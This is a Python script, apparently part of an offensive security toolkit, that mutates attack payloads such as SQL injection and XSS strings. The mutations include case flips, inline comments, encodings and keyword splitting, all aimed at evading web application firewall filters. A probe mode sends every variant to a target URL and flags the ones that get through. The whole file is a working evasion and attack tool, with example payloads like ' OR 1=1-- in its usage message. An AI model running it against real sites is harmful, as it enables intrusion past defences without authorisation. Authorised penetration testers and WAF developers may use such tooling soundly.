#!/usr/bin/env python3
"""offensive-waf-bypass - payload mutation engine.

Takes one payload and produces the mutations that survive naive WAF regexes:
case flips, inline comments, whitespace substitution, URL/double-URL encoding,
unicode, chunked keywords, and keyword splitting. Probe mode sends each variant
and reports which one behaved differently from the blocked baseline.
"""
import argparse
import base64
import os
import random
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net


def mut_case(p):
    return "".join(c.upper() if random.random() > 0.5 else c.lower() for c in p)


def mut_comment(p):
    # SELECT -> SEL/**/ECT  (MySQL), juga untuk UNION
    out, i = [], 0
    while i < len(p):
        out.append(p[i:i + 3])
        i += 3
        if i < len(p):
            out.append("/**/")
    return "".join(out)


def mut_space(p):
    return p.replace(" ", "/**/").replace(" ", "+")


def mut_url(p):
    return urllib.parse.quote(p, safe="")


def mut_double_url(p):
    return urllib.parse.quote(urllib.parse.quote(p, safe=""), safe="")


def mut_unicode(p):
    return "".join(f"%u00{ord(c):02x}" if c.isalnum() else c for c in p)


def mut_html_entity(p):
    return "".join(f"&#x{ord(c):x};" for c in p)


def mut_chunk(p):
    #SELECT/**/1 */ -> pecah keyword per huruf dengan komentar
    parts = []
    for c in p:
        parts.append(c)
        if c.isalpha() and random.random() > 0.6:
            parts.append("/**/")
    return "".join(parts)


def mut_newline(p):
    return p.replace(" ", "%0a").replace(" ", "%09")


def mut_concat(p):
    # SEL' 'ECT -> SEL||'a'||ECT (concat trick)
    return p.replace("SELECT", "SEL'||'ECT").replace("UNION", "UN'||'ION")


MUTATORS = {
    "case": mut_case, "comment": mut_comment, "space": mut_space, "url": mut_url,
    "double-url": mut_double_url, "unicode": mut_unicode, "entity": mut_html_entity,
    "chunk": mut_chunk, "newline": mut_newline, "concat": mut_concat,
}


def run(a):
    log.banner("waf bypass")
    payload = a.payload
    if not payload:
        log.err("--payload '<script>alert(1)</script>' atau --payload \"' OR 1=1--\"")
        return 1

    variants = {}
    if a.only:
        for k in a.only:
            if k in MUTATORS:
                variants[k] = MUTATORS[k](payload)
    else:
        for k, fn in MUTATORS.items():
            variants[k] = fn(payload)

    variants["base64"] = base64.b64encode(payload.encode()).decode()
    variants["raw"] = payload

    for k, v in variants.items():
        log.raw(f"  {k:<12} {v[:120]}")

    if not a.url:
        return 0

    log.info("probe ke target")
    base = net.get(a.url, timeout=a.timeout)
    blen = base.length
    blocked = base.status in (403, 406, 429)

    for k, v in variants.items():
        u = a.url.replace("FUZZ", urllib.parse.quote(v, safe=""))
        r = net.get(u, timeout=a.timeout)
        delta = abs(r.length - blen)
        verdict = "SAMA"
        if r.status and r.status < 400 and blocked:
            verdict = "LOLOS"
        elif delta > 40:
            verdict = "BEDA"
        log.ok(f"{k:<12} {r.status} {r.length}b {verdict}")
        if verdict == "LOLOS":
            log.ok(f"    varian yang tembus: {v[:80]}")

    if a.evidence:
        log.save(a.evidence, "waf-bypass.txt",
                 "\n".join(f"{k}\t{v}" for k, v in variants.items()))
    return 0


def add_args(p):
    p.add_argument("--payload", default="")
    p.add_argument("--url", default="", help="URL dengan FUZZ")
    p.add_argument("--only", nargs="*", default=None)
    p.add_argument("--timeout", type=float, default=12)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_waf_bypass", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
